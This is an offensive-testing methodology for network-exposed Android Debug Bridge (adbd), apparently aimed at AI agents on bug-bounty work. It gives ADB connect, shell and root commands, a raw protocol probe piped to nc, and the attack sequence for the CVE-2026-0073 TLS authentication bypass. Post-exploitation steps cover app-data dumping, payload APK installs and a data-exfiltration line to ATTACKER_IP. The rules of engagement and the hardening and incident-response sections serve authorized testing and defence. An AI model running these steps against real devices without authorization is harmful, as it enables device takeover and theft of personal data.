---
technology: "Android Debug Bridge daemon (adbd) — network-exposed ADB"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1 (upstream-only new unit)
source: "rewritten from HackTricks (src/network-services-pentesting/5555-android-debug-bridge.md), CC BY-NC 4.0, accessed 2026-11-13; enriched 2026-12-02 against AOSP primary sources and the CVE-2026-0073 advisory trail"
status: upstream-only
last-refresh: 2026-12-02
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference and primary sources. Verified 2026-11-13 against: AOSP docs/dev/adb_wifi.md (android-vts-15.0_r2) — legacy 'adb tcpip 5555' + 'adb connect' flow unencrypted per AOSP; keystore /data/misc/adb/adb_keys; pairing via RSA-2048/x509 + six-digit code or QR; Wireless-debugging random port, TLS (A_STLS) vs legacy A_AUTH greeting; mDNS types _adb._tcp, _adb-tls-pairing._tcp, _adb-tls-connect._tcp; developer.android.com adb docs (shell, install, forward/reverse semantics); CNXN probe packet bytes (CNXN / 0x01000001 / maxdata 4096 / 'host::') per the Hagaseca worm analysis referenced upstream; msfvenom flags cross-checked where used. Enrichment wave 2026-12-02 (Claude Opus 4.8 + web research): added the CVE-2026-0073 live technique (adbd TLS certificate-verification auth bypass), verified against the Android Security Bulletin 2026-05-01 (source.android.com — System/adbd, RCE, Critical, Android 14/15/16/16-qpr2, fixed patch level 2026-05-01, AOSP commit 842d331f) and two writeups (mobile-hacker.com 2026-05-12, barghest.asia 2026-05-05: vulnerable function adbd_tls_verify_cert in daemon/auth.cpp, EVP_PKEY_cmp() non-zero-return misuse — a -1 'different key types' result from presenting an EC P-256/Ed25519 client cert against RSA-only stored keys is treated as a match; precondition = at least one prior host key in adb_keys; same EVP_PKEY_cmp misuse class as CVE-2020-16088). Protocol command constants re-verified (A_CNXN 0x4e584e43, A_AUTH 0x48545541, A_STLS 0x534C5453, A_SYNC 0x434e5953, STLS version 0x01000000, magic = command ^ 0xffffffff) against AOSP docs/dev/protocol.md, types.h (amessage struct), and adb.h. adb man page (docs/user/adb.1.md v1.0.41) for connect/pair/tcpip/root/keygen syntax and $ADB_VENDOR_KEYS/$ADB_MDNS_AUTO_CONNECT; wireless properties persist.adb.tls_server.enable / service.adb.tls.port / persist.adb.wifi.guid / ctl.start=mdnsd per adb_wifi.md; mass-exposure context (2026 xlabs_v1 Mirai-derived ADB/5555 botnet; ESET TZRat Dec 2026 persisting adbd) as threat framing only, not technique. No pre-2026 CVE claims — the classic surface is the daemon by design. Companion overview: [[adbd|adbd]]."
---

# adbd bug bounty methodology

Target model: adbd reachable on the network — TCP/5555 (classic plaintext listener) or a dynamic TLS port advertised over mDNS (Android 11+ Wireless debugging). End state: interactive shell on the device, typically uid `shell`; root on permissive builds. The only gate is authentication state (`ro.adb.secure`) or pairing — and, on unpatched Android 11–16, a certificate-verification bug (CVE-2026-0073) that collapses the TLS gate entirely for any device that has ever been paired. Scope note: a connected device is a person's phone or a payment terminal — treat app data as sensitive and stay inside the authorization.

**Audience and rules of engagement.** This assumes written authorization, respect for the program's rules, and single-request, low-volume, evidence-oriented testing. The adbd surface has three temptations that are out of bounds unless explicitly permitted and monitored: scanning address ranges for open 5555 (that is literally worm behavior — see the noise discipline section), brute-forcing a six-digit pairing code, and state-changing device actions (installs, `am`/`pm` writes, reboots) on a device you do not own. A connected shell is total device control; everything you do is attributable to the device owner.

## Where the money is (triage priority)

Work these in order on a fresh target. Reachability plus `ro.adb.secure=0` is the classic instant win; CVE-2026-0073 is the 2026 addition that turns "the device demanded TLS auth, so I stopped" into a shell.

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | TCP/5555, `ro.adb.secure=0` | reachability only | yes | immediate shell → install/pivot — **Critical** |
| 2 | Wireless-debugging TLS path, unpatched (CVE-2026-0073) | device paired once before; patch < 2026-05-01 | yes (no "Allow" tap, no pairing code) | shell as `shell` with a mismatched-type client cert — **Critical** |
| 3 | `adb root` acceptance | userdebug/eng build | post-shell | uid 0 — **Critical** |
| 4 | Wireless debugging pairing | six-digit code shown on device | needs the code (one-time) | long-lived TLS-trusted key in the keystore — **High** |
| 5 | TCP/5555, `ro.adb.secure=1` | key in device keystore | no (needs pre-authorized RSA key) | shell — only with prior trust |
| 6 | CNXN/STLS/AUTH probe reply | none | yes | listener classification — **recon/detection signal** |

The original triage table (gate-centric) is preserved below for the same rows read a different way:

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| TCP/5555, `ro.adb.secure=0` | reachability | yes | immediate shell → install/pivot — Critical |
| TCP/5555, `ro.adb.secure=1` | key in device keystore | no (needs pre-authorized RSA key) | shell — only with prior trust |
| Wireless debugging pairing | six-digit code shown on device | needs the code (one-time) | long-lived TLS-trusted channel — High |
| CNXN probe reply | none | yes | AUTH vs CNXN classification — recon |
| `adb root` acceptance | userdebug/eng build | post-shell | uid 0 — Critical |

## Noise and scope discipline (what NOT to do at volume)

The ADB wire protocol is the one surface where your reconnaissance tool and the adversary's propagation tool are byte-identical. The worm families that have fed on exposed 5555 for years — ADB.Miner (2018) onward, and in 2026 the Mirai-derived `xlabs_v1` DDoS botnet that scans 5555 to enlist Android TV boxes, set-top boxes and IoT hardware — all begin with exactly the CNXN probe in Phase 2, fanned across address space. Three rules keep you on the right side of that line:

- **No range scanning for 5555.** Test only the in-scope hosts the program named. A single operator sending CNXN probes across a /16 is the textbook detection signal defenders alert on; doing it yourself is indistinguishable from the botnet and usually out of scope.
- **No pairing-code brute force.** The code is six digits, but it is one-time, bound into the SPAKE2/TLS exchange, and a wrong attempt is handled identically to a dropped connection — you get no oracle, and hammering it is an abuse pattern, not a technique. Obtain the code through authorized UI access (see Phase 4), or report the exposure without it.
- **No state changes on a device you do not own.** `adb install`, `am`/`pm` writes, `settings put`, `reboot`, file writes — all gated behind explicit authorization. A read-only shell plus `getprop`/`ls` evidence is almost always enough to prove the finding. State-changing actions are called out explicitly in each phase below.

One probe per host, captured and logged, is the whole recon budget for an unauthenticated listener.

## Phase 1 — connect and enumerate

**Preconditions:** the host is in scope; TCP/5555 (or the mDNS-advertised TLS port from Phase 4) is reachable; you have `adb` (platform-tools) on your box. Capture `adb version` — client behavior (default maxdata, mDNS backend) shifts across releases, and the man page you are working from is `adb` 1.0.41 / platform-tools 37.x.

```bash
adb connect TARGET_IP:5555        # default classic port; omit :5555 for the same result
adb devices -l                    # want "device"; "unavailable/offline" = daemon odd; "unauthorized" = auth ON
adb shell                         # interactive shell, uid usually shell
adb shell 'id; getenforce; getprop ro.adb.secure ro.debuggable service.adb.tcp.port'
adb root || true                  # works on eng/userdebug/insecure builds, many emulators and IoT images
```

Expected output, open-listener case — the finding:

```
$ adb devices -l
List of devices attached
TARGET_IP:5555   device product:... model:... device:...

$ adb shell 'id; getenforce; getprop ro.adb.secure ro.debuggable service.adb.tcp.port'
uid=2000(shell) gid=2000(shell) ... context=u:r:shell:s0
Permissive                       # or Enforcing — record it
[ro.adb.secure]: [0]             # 0 = open; 1 = key-gated
[ro.debuggable]: [1]
[service.adb.tcp.port]: [5555]
```

**Decision points:**

- `device` in `adb devices` + a shell prompt = **open listener, Critical.** Stop escalating, capture evidence, report.
- `unauthorized` = `ro.adb.secure=1`. Without a pre-authorized key in the device keystore or the pairing code (Phase 4) the classic path is closed — but if the device speaks TLS (replies `STLS`, not `AUTH`, to the Phase 2 probe) and has been paired before, pivot to the CVE-2026-0073 technique below before concluding "no path." Otherwise report the exposure, not a breach.
- `offline`/`unavailable` = the daemon answered oddly (version skew, half-open `tcpip` state, a honeypot). Re-run Phase 2's raw probe to classify before trusting the `adb` client's label.
- A `CNXN`-only response with no AUTH step is the open-listener case confirmed at the protocol layer.
- Record `getenforce` (SELinux `Enforcing`/`Permissive`) — it shapes post-exploitation reach even at uid `shell`.
- `adb root` returning `restarting adbd as root` then a uid-0 shell on reconnect = **userdebug/eng build, Critical escalation.** On production builds it returns `adbd cannot run as root in production builds` — not a failure of your test, a property of the target; note it.

**Evidence to capture:** the `adb devices -l` line, the `id`/`getenforce`/`getprop` block verbatim, and the build fingerprint (`getprop ro.build.fingerprint`). That four-property block is also exactly what an IR team needs to explain why the port was open (Phase 5).

## Phase 2 — raw protocol probe (fingerprint without adb)

When you should not or cannot run `adb` against the endpoint, one packet classifies it. The ADB wire protocol opens with a 24-byte message header (the `amessage` struct: `command`, `arg0`, `arg1`, `data_length`, `data_check`, `magic`, where `magic = command ^ 0xffffffff`) followed by a payload. A `CNXN` connect message carries the version `0x01000001`, a maxdata value, and the system identity string `host::`:

```bash
probe=434e584e01000001000010000600000032020000bcb1a7b1686f73743a3a
printf '%s' "$probe" | xxd -r -p | nc -w 2 TARGET_IP 5555 | xxd -g1
# first reply bytes classify the listener (see table)
```

The first four bytes of the reply are an ASCII command name read little-endian off the wire. Verified constants (AOSP `docs/dev/protocol.md`, `adb.h`):

| Reply first 4 bytes | Command | Hex (`command`) | Meaning for you |
|---|---|---|---|
| `CNXN` | A_CNXN | `0x4e584e43` | connection accepted — auth is **off**, straight to shell (Phase 1) |
| `AUTH` | A_AUTH | `0x48545541` | legacy RSA challenge — key-gated; not CVE-2026-0073-eligible |
| `STLS` | A_STLS | `0x534C5453` | TLS-first (Wireless debugging) — **the CVE-2026-0073 path if the device was paired before** |

(`A_SYNC = 0x434e5953`; the STLS version is `0x01000000`.) The legacy `tcpip` socket "greets all communication attempts with an A_AUTH packet"; the wireless-debugging socket "opens communication with A_STLS." So the probe is now a three-way classifier, and an `STLS` reply is not a dead end — it is the entry condition for the technique in the next section.

A protocol response is a fingerprint, not a compromise — the same probe is what ADB-speaking worms (ADB.Miner, the 2026 `xlabs_v1` botnet) use to find victims, which makes it a high-confidence detection signal for the defenders' report. **Evidence:** the raw reply bytes (`xxd -g1` output), the classified command, and a note that the probe was a single packet to one in-scope host.

## Phase 2b — CVE-2026-0073: TLS certificate-verification auth bypass (the 2026 live technique)

This is the current-year reason an `STLS`/`unauthorized` result is worth pursuing. On Android 11–16 before the **2026-05-01** security patch level, adbd's wireless-debugging TLS client-certificate check can be bypassed with a client certificate whose key type does not match the stored keys — no pairing code, no "Allow" tap, no user interaction.

**Root cause (third-party code analysis; mechanism not in the vendor bulletin).** In `adbd_tls_verify_cert` (`daemon/auth.cpp`), adbd loads each stored host key as **RSA only** (`android_pubkey_decode` → `EVP_PKEY_set1_RSA`) and compares it to the peer's certificate key with:

```cpp
// VULNERABLE (CVE-2026-0073) — any non-zero EVP_PKEY_cmp result is treated as a match
if (EVP_PKEY_cmp(known_evp.get(), evp_pkey.get())) {   // 1 match, 0 mismatch, -1 type-differ, -2 unsupported
    verified = true;                                   // -1 is truthy -> "verified"
}

// SECURE — require an exact, same-type match
if (EVP_PKEY_cmp(known_evp.get(), evp_pkey.get()) == 1) {
    verified = true;
}
```

`EVP_PKEY_cmp()` historically returns `1` (match), `0` (same-type mismatch), `-1` (key types differ), `-2` (unsupported). A same-type RSA mismatch returns `0` and is correctly rejected — but presenting an **EC P-256 or Ed25519** client certificate makes the comparison cross-type, returns `-1`, and `if (-1)` is truthy, so adbd authorizes the attacker. This is the same `EVP_PKEY_cmp` misuse class as CVE-2020-16088 (OpenIKED); BoringSSL has since narrowed the function to return only `{0, 1}`.

**Preconditions — all required:**

- Device patch level **before 2026-05-01** (Android 14/15/16/16-qpr2 confirmed affected; the TLS path exists Android 11+).
- The device has been **paired with some host at least once** — `/data/misc/adb/adb_keys` must hold at least one RSA key. You do **not** need that host's private key, or any pairing code. An empty keystore → the loop never runs → no bypass.
- Wireless debugging (or an exposed TLS-speaking adbd) reachable, and the probe from Phase 2 returns `STLS` (not `AUTH`).
- Network-adjacent position (same LAN); the bulletin classifies it as "remote (proximal/adjacent)."

**Protocol sequence (per the writeups):** open TCP → send cleartext `CNXN` (version `0x01000001`) → device replies `STLS` (if it replies `AUTH`, the verifier is not reached — legacy path, not vulnerable) → reply `STLS` echoing the device's `arg0` as the version → begin a TLS 1.3 handshake presenting an EC P-256 / Ed25519 client certificate → adbd calls `adbd_tls_verify_cert` and authorizes you → resume ADB framing over TLS, expect `CNXN` → send `OPEN` for `shell:` → expect `OKAY` (not `CLSE`).

**Impact:** a shell as `uid=2000(shell)`, context `u:r:shell:s0` — not root, but full `pm`/`am`/`run-as`/`forward` control (Phase 3). **Severity: Critical** (vendor rating; RCE).

**Evidence to capture:** the `STLS` reply classifying the target as eligible; the device `ro.build.version.security_patch` value (proving patch level `< 2026-05-01`); and a single successful `shell:` `OKAY`. Do not weaponize beyond the minimal proof — one shell and a `getprop` is the PoC. **Reporting fix:** update to the 2026-05-01 patch level (AOSP commit `842d331f`), and disable Wireless debugging in Developer options as an interim mitigation.

## Phase 3 — post-exploitation (shell obtained)

**Precondition:** an interactive shell from Phase 1, 2b, or 4. All read-only enumeration below is safe on an authorized target; the install/launch/pivot steps are state-changing and gated.

Enumerate and capture (read-only):

```bash
pm list packages -3               # third-party apps
pm path SOME_PKG                  # APK location
# debuggable app without root:
run-as SOME_PKG sh -c 'cd /data/data/SOME_PKG && tar cf - .' | tar xf - -C ./loot/SOME_PKG
# with root: cp -a /data/data/SOME_PKG /sdcard/loot && adb pull /sdcard/loot
```

`run-as SOME_PKG` only works where the app is marked `debuggable` in its manifest — on a production app it returns `run-as: package not debuggable`. That error is itself signal: it tells you the app resists uid-`shell` data theft, and you need `adb root` (Phase 1) or a root build to reach its `/data/data`.

High-value artifacts: `/data/system/users/0/accounts.db` (AccountManager), `/data/misc/wifi/` on older builds, per-app SQLite and `shared_prefs` under `/data/data/<pkg>`, and `/data/misc/adb/adb_keys` (the trusted-host list — reading it enumerates who else can connect; root usually required).

Code execution and delivery (**state-changing — authorization-gated**):

```bash
adb install -r -g payload.apk     # -g auto-grants all runtime permissions in the manifest; -r reinstall keeping data
adb install -t test-only.apk      # -t REQUIRED to install an APK built test-only
adb shell monkey -p SOME_PKG -c android.intent.category.LAUNCHER 1   # launch it
adb shell am start -n SOME_PKG/.SomeActivity                       # ...or start components directly
adb shell am broadcast -a SOME_ACTION
```

Pivoting (works without root — `forward`/`reverse` are host-side routing, not device state, but treat any exfil as data handling under the RoE):

```bash
adb forward tcp:2222 tcp:22       # host reaches a device-local SSH (e.g. Termux/dropbear)
adb reverse tcp:1080 tcp:1080     # device apps can now use your host's service as 127.0.0.1:1080
# exfiltration without sdcard writes:
adb shell "tar cf - /data/data/SOME_PKG" | nc ATTACKER_IP 9000     # with `nc -lvp 9000 > loot.tar` on your host
```

**Evidence to capture:** `id` (proves the uid you reached), the targeted `pm path`/`run-as` result that demonstrates data access, and a redacted sample of one sensitive file — never exfiltrate more than the proof needs, and clean up anything you push.

## Phase 4 — Wireless debugging (Android 11+)

Modern devices pair over TLS with a one-time code and random ports; do not assume 5555. The surface is discoverable over mDNS and gated by a pairing step.

```bash
adb mdns check                    # confirms the mDNS backend is up (e.g. "Openscreen discovery")
adb mdns services                 # look for _adb._tcp, _adb-tls-pairing._tcp, _adb-tls-connect._tcp
adb pair TARGET_IP:PAIRING_PORT   # enter the six-digit code from Developer options > Wireless debugging
adb connect TARGET_IP:CONNECT_PORT
```

Expected `adb mdns services` shape (ports are random for the TLS services; `_adb._tcp` is the legacy plaintext listener, typically 5555):

```
List of discovered mdns services
adb-SERIAL-xxxx   _adb._tcp.              TARGET_IP:5555
adb-GUID          _adb-tls-pairing._tcp.  TARGET_IP:43811   # pairing server active (code being shown)
adb-SERIAL-xxxx   _adb-tls-connect._tcp.  TARGET_IP:44643   # TLS adbd ready for a paired host
```

The three service types and their meaning (AOSP `docs/dev/adb_wifi.md`): `_adb._tcp` = legacy `adb tcpip <PORT>` listener (plaintext); `_adb-tls-pairing._tcp` = the pairing server is live (a code is on screen right now — a timing signal); `_adb-tls-connect._tcp` = the TLS server is up. Device-side properties that explain the state: `persist.adb.tls_server.enable` (toggled by the "Use wireless debugging" checkbox), `service.adb.tls.port` (the random TLS port adbd chose), `persist.adb.wifi.guid` (feeds the service instance name), and `ctl.start=mdnsd`.

**Decision points:**

- `_adb-tls-pairing._tcp` present = a code is being displayed. With authorized UI access (physical, kiosk, MDM screenshot, shoulder-surf) run `adb pair` with that code; success writes a **persistent trusted key** into `/data/misc/adb/adb_keys`, converting one-time UI access into a long-lived channel. Without the code, stop — do **not** brute-force it (noise discipline).
- `_adb-tls-connect._tcp` present but no code on screen = the device is in the "already paired" state. This is precisely the CVE-2026-0073 precondition — the keystore is non-empty. Pivot to Phase 2b against the TLS port.
- Legacy `_adb._tcp` present alongside the TLS services = some OEM engineering images still expose unauthenticated ADB over TCP next to Wireless debugging; check the plaintext port before fighting TLS.

The pairing code is the entire secret for the pairing path: it is bound into the SPAKE2 exchange together with a TLS-session exporter value, so it cannot be replayed off-path and a wrong attempt is indistinguishable from a dropped connection (hence no brute-force oracle). **Evidence:** the `adb mdns services` listing, which service types were present, and — if you paired under authorization — the new key appearing in `adb_keys`.

## Phase 5 — incident-response queries (authorized connection)

Read-only triage once you hold an authorized connection — these explain why the port is open and what a defender must turn off:

```bash
adb -s TARGET_IP shell 'getprop ro.adb.secure ro.build.version.security_patch service.adb.tcp.port service.adb.tls.port; settings get global adb_enabled adb_wifi_enabled'
adb -s TARGET_IP shell 'settings get secure enabled_accessibility_services'   # unexpected accessibility = implant territory
adb -s TARGET_IP shell 'pm list packages -f -3; ss -ltnp'
adb -s TARGET_IP shell 'ls -l /data/misc/adb/adb_keys'   # enumerate trusted keys (root usually required)
```

Add `ro.build.version.security_patch` to the triage — a value `< 2026-05-01` on a Wireless-debugging device is the CVE-2026-0073 exposure stated as a patch fact, which is far more actionable in a report than "I got a shell." A device whose `adb_keys` holds keys the owner does not recognize, or `enabled_accessibility_services` naming an app the owner never installed, is implant territory (cf. ESET's TZRat, which keeps adbd listening across reboots) — flag it, do not clean it.

Hardening lines for the report: `settings put global adb_enabled 0`, `setprop service.adb.tcp.port -1`, `stop adbd; start adbd`; patch to `2026-05-01`+ for CVE-2026-0073; container deployments must publish ADB on loopback (`127.0.0.1:5555`) behind an authenticated tunnel, never `0.0.0.0`.

## Code-level failure modes (VULNERABLE / SECURE)

adbd is a daemon, not an app framework, so most findings are configuration and protocol state rather than source — but three code-level patterns recur in the vendor/OEM/container layer and belong in a remediation section.

**1. The certificate-comparison bug itself (CVE-2026-0073)** — see Phase 2b for the `EVP_PKEY_cmp` pair. The generalizable lesson for any reviewer: a key/cert comparison must test for the one success value, never truthiness, because the error returns (`-1`, `-2`) of a tri-state compare are non-zero.

**2. Auth gate defeated by an insecure build property.** The entire network-ADB gate is one property; shipping a production image with it relaxed is the single most common OEM/IoT failure:

```ini
# VULNERABLE — engineering/userdebug values shipped on a production image
ro.adb.secure=0        # adbd never demands the RSA challenge — anyone who reaches the port gets a shell
ro.debuggable=1        # enables `adb root`, run-as on all apps, broad shell reach

# SECURE — production gating
ro.adb.secure=1        # RSA host-key challenge required; keystore is the allowlist
ro.debuggable=0        # `adb root` refused: "adbd cannot run as root in production builds"
```

Test: the Phase 1 `getprop ro.adb.secure ro.debuggable` block reads these directly; a `[0]`/`[1]` pair on anything shipping to end users is the finding.

**3. Container/orchestration exposure.** Cloud-Android farms (Redroid-style) and emulator fleets publish adbd to the world:

```yaml
# VULNERABLE — adbd reachable from any network
ports: ["0.0.0.0:5555:5555"]     # or a cloud security group allowing 5555/tcp inbound

# SECURE — loopback only, reached through an authenticated tunnel
ports: ["127.0.0.1:5555:5555"]   # operators connect over SSH/VPN, never raw 5555
```

Test from outside: a successful `adb connect` from an address that is not the orchestration host is the finding; combine with Phase 1 to show it yields a shell.

## Verified CVE quick table

Weighted to the current-year advisory that defines a live technique. The classic open-5555 / `ro.adb.secure=0` surface is **not a CVE** — it is the daemon working as designed, which is why it has fuelled worm families (ADB.Miner, 2018 onward) for years; that context is one line, the technique is the product.

| Component | CVE | Problem | Precondition | Fixed |
|---|---|---|---|---|
| adbd (Android 14/15/16/16-qpr2) | **CVE-2026-0073** (Critical, RCE) | Wireless-debugging TLS client-cert check treats `EVP_PKEY_cmp`'s `-1` (key-type mismatch) as a match in `adbd_tls_verify_cert`; an EC P-256 / Ed25519 client cert authorizes an attacker with no pairing code or user interaction | device paired once before (non-empty `adb_keys`); TLS path reachable (`STLS` reply); patch `< 2026-05-01` | patch level **2026-05-01** (AOSP `842d331f`); interim: disable Wireless debugging |
| ADB protocol / exposed 5555 | *(no CVE — by design)* | `ro.adb.secure=0` listener grants shell to anyone who reaches the port | reachability only | not a patch — bind to loopback, set `ro.adb.secure=1`, `adb_enabled=0` |

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove. For each, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated TCP connection yields a shell | the Phase 2 probe returns `AUTH`/`STLS` (not `CNXN`) **and** `adb devices` shows `unauthorized`, with no pre-authorized key |
| A paired-but-locked device can be reached without the pairing code | the TLS verifier rejects a mismatched-type client cert — patch level is `≥ 2026-05-01`, or the keystore is empty (CVE-2026-0073 closed) |
| `shell` uid can read a target app's private data | the app is not `debuggable` (`run-as` refused) **and** `adb root` is refused (production build) |
| The device exposes a long-lived trust foothold | `adb_keys` holds only keys the owner recognizes, and no legacy `_adb._tcp` listener runs beside the TLS services |
| Application/device data crosses a boundary an attacker can observe | the classic channel is not plaintext 5555 on a shared segment; TLS (Wireless debugging) is in use and the legacy listener is off |
| The listener is reachable from outside its intended network | `adb connect` from a non-orchestration address is refused — adbd is bound to loopback behind a tunnel |

The one claim you can rarely close from outside: whether a device *has ever been paired* (the CVE-2026-0073 keystore precondition) without already holding a shell. Name it as a conditional in the report — "any previously-paired, unpatched device on this segment is exploitable" — rather than asserting a specific device's keystore state you could not read.

## Tool mapping (in prose)

The adb client itself is the entire toolkit (connect, shell, pm/am settings wrappers, forward/reverse, `mdns`, `pair`); netcat plus xxd for the raw CNXN/STLS/AUTH probe; a TLS client that can present an attacker-chosen EC/Ed25519 client certificate (for the CVE-2026-0073 handshake — the BARGHEST MESH tooling is the named research harness); any APK build chain (msfvenom's `-f raw`/APK payloads or a signed test APK via `adb install -g`/`-t`) for delivery; an mDNS browser or `adb mdns services` for discovery. Bug classes: CWE-295 (improper certificate validation — CVE-2026-0073), CWE-306 (missing authentication on engineering/vendor builds), CWE-319 (plaintext classic channel), CWE-287 (pairing-code trust bootstrap), CWE-732 (shell uid privilege assumptions).

## References

- AOSP, ADB Wifi architecture (`docs/dev/adb_wifi.md`) — mDNS service types, keystore paths, A_STLS vs A_AUTH greeting, random TLS port, RSA-2048/x509 pairing — https://android.googlesource.com/platform/packages/modules/adb/+/refs/heads/main/docs/dev/adb_wifi.md
- AOSP, ADB wire protocol (`docs/dev/protocol.md`) — command constants A_CNXN/A_AUTH/A_STLS/A_SYNC, STLS version — https://android.googlesource.com/platform/packages/modules/adb/+/refs/heads/main/docs/dev/protocol.md
- AOSP, `types.h` — the 24-byte `amessage` header struct (`magic = command ^ 0xffffffff`) — https://android.googlesource.com/platform/packages/modules/adb/+/refs/heads/main/types.h
- AOSP, adb man page (`docs/user/adb.1.md`, v1.0.41) — connect/pair/tcpip/root/keygen syntax, `$ADB_VENDOR_KEYS`, `$ADB_MDNS_AUTO_CONNECT` — https://android.googlesource.com/platform/packages/modules/adb/+/refs/heads/main/docs/user/adb.1.md
- Android developer docs, adb — connect/tcpip/pair/install/forward, `adb mdns` diagnostics, wireless debugging — https://developer.android.com/tools/adb
- Android Security Bulletin, May 2026 (2026-05-01) — CVE-2026-0073: System/adbd, RCE, Critical, Android 14/15/16/16-qpr2, AOSP commit 842d331f — https://source.android.com/docs/security/bulletin/2026/2026-05-01
- Mobile Hacker, "Android RCE via Wireless Debugging" (2026-05-12) — preconditions (prior pairing, same-network, no user interaction), affected devices — https://www.mobile-hacker.com/2026/05/12/android-rce-via-wireless-debugging-from-network-access-to-shell/
- BARGHEST, "CVE-2026-0073 — ADB TLS Auth Bypass" (2026-05-05) — `adbd_tls_verify_cert` / `EVP_PKEY_cmp` `-1`-is-truthy mechanism, EC P-256/Ed25519 client cert, protocol sequence, EVP_PKEY_cmp misuse lineage (CVE-2020-16088) — https://barghest.asia/blog/cve-2026-0073-adb-tls-auth-bypass/
- SecurityWeek / NSFOCUS — ADB.Miner and ADB.Mirai, the exposed-5555 worm lineage (threat context) — https://www.securityweek.com/botnet-targets-open-ports-android-devices/
- Security Boulevard / Hunt.io — 2026 `xlabs_v1` Mirai-derived ADB/5555 DDoS botnet (threat context) — https://securityboulevard.com/2026/05/mirai-based-xlabs_v1-botnet-exploits-android-debug-bridge-to-hijack-iot-devices/
- Help Net Security / ESET — TZRat Android malware persisting adbd on 5555 (threat context) — https://helpnetsecurity.com/2026/12/01/eset-tzrat-android-malware
- Companion overview: [[adbd|adbd]]
